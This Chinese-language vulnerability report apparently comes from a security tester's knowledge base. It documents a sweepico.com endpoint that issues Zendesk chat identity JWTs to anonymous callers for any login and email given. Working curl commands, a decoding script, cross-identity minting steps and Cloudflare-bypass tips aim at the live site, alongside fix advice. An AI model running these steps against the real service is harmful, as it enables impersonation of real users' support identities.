# sweepico.com 未授权签发 Zendesk 客服身份 JWT

## 一句话结论
`POST https://sweepico.com/api/chat/auth/` 对**任意匿名调用者**签发由服务端 HMAC 签名、供 Zendesk Web Widget `zE('messenger','loginUser')` 使用的**客服身份 JWT**。claims 仅 `{scope:"user", external_id, iat}`，其中
`external_id = "user-<login>-<email>-undefined"` 由请求体字段直接拼接，不校验归属、不校验账号存在、不与会话 Cookie 绑定、**无 exp**、接口**无限速**。

## 前置条件
- 无需账号 / Cookie / 验证码 / API key。
- 能访问 `https://sweepico.com`（Cloudflare 前置，普通 curl 即可；本机若配了系统代理，用 `--noproxy '*'` 直连，避免落到不同边缘导致误判）。
- 若要**冒充某真实玩家已有的 Zendesk 会话身份**，还需知道其 `login`(=userId) 与 `email` —— 这是全链唯一卡点（见「局限」）。

## 复现步骤

### 0) 确认令牌用途（可选）
```
GET https://sweepico.com/api/rest/app/init/
```
响应 `data.chat` 会被前端交给 `zE('messenger','loginUser')`；Zendesk snippet key 形如 `e96ff61c-e356-4154-b2bf-0baf255d7997`（公开值，页面源码可见）。

### 1) 匿名基线：空 body
```bash
curl -sS --noproxy '*' -X POST 'https://sweepico.com/api/chat/auth/' \
  -H 'Content-Type: application/json' -d '{}'
```
期望：
```
HTTP/2 200
{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6ImFwcF8..."}
```
解 payload：
```json
{"scope":"user","external_id":"user-undefined-undefined","iat":<ts>}
```
`undefined` 字面量证明 `login`/`email` 是请求体裸拼、无默认值。

### 2) 指定自报 login / email
```bash
curl -sS --noproxy '*' -X POST 'https://sweepico.com/api/chat/auth/' \
  -H 'Content-Type: application/json' \
  -d '{"login":"1812261","email":"attacker@example.com"}'
```
解码：
```bash
python3 - <<'PY'
import json,base64
t=<上一步返回的 token>
h,p,_=t.split('.')
d=lambda s: json.loads(base64.urlsafe_b64decode(s+'='*(-len(s)%4)))
print(d(h)); print(d(p))
PY
```
期望：
```
header : {"alg":"HS256","typ":"JWT","kid":"app_<hex>"}
payload: {"scope":"user","external_id":"user-1812261-attacker@example.com-undefined","iat":1794419195}
```
判据：HTTP 200 且 `payload.external_id` **精确等于** `user-<login>-<email>-undefined`。
`kid=app_...` 表明这是 Zendesk 侧按集成 app key 校验的 JWT。

### 3) 令牌与会话不绑定（跨身份铸造）
带任意已登录账号 A 的 Cookie，body 填账号 B 的 `login`/`email`：
```
POST /api/chat/auth/   Cookie: PHPSESSID=<A 的会话>
{"login":"<B 的 userId>","email":"<B 的 email>"}
```
期望：仍返回 `external_id = user-<B>-<B>-undefined`，与匿名同 body 结果一致。
反向也成立：空 body 时即使登录也不带任何身份。

### 4) 限速
同 body 连发 12 次，无 429 / 无挑战页。

## 判据汇总
- `200 + {"token":...}`，payload 只有 `scope/user external_id/iat`；
- `external_id` 随请求体 `login`/`email` 线性变化，缺字段即写 `undefined`；
- 无 `exp` / `name` / `email` claim；
- header 含 `kid=app_...`。

## 失败时的常见原因
- **Cloudflare 挑战 / 403**：补浏览器 UA 与 `Referer: https://sweepico.com/`，或换出口。
- **502 / 证书/连接异常**：本机系统代理干扰，必须 `curl --noproxy '*'`。
- **404 / 301**：路径必须带结尾斜杠 `/api/chat/auth/`。
- **401 / 404 且前端正常**：站点改版，签发逻辑可能移入会话内；先 `GET /api/rest/app/init/` 看 `data.chat` 是否仍指向 zendesk messenger，再决定是否继续。

## 局限（重要，勿直接当 ATO 报）
- **Zendesk 侧是否真正接受该 JWT**（能否以该 `external_id` 读到/写入既有客户对话）按授权约束**未实测**。
- 前端暴露面**没有 email**（同目标的 `password/request-restore` 只能做存在性枚举，见知识库 `sweepico-password-request-restore-unauth-email-enum-tries-le`），因此「冒充某个真实玩家既有 Zendesk 身份」的冒充前置未成立。
- 当前定性：**未授权身份令牌铸造 + 接口设计缺陷（审计/记录注入面）**，不是完整账号接管。

## 修复建议
1. 身份取自服务端会话，忽略请求体里的 `login`/`email`；
2. 签发前置鉴权 + 限速，JWT 加短 `exp`；
3. `external_id` 用不可枚举内部 ID 或 HMAC，不要拼可枚举的 login/email。
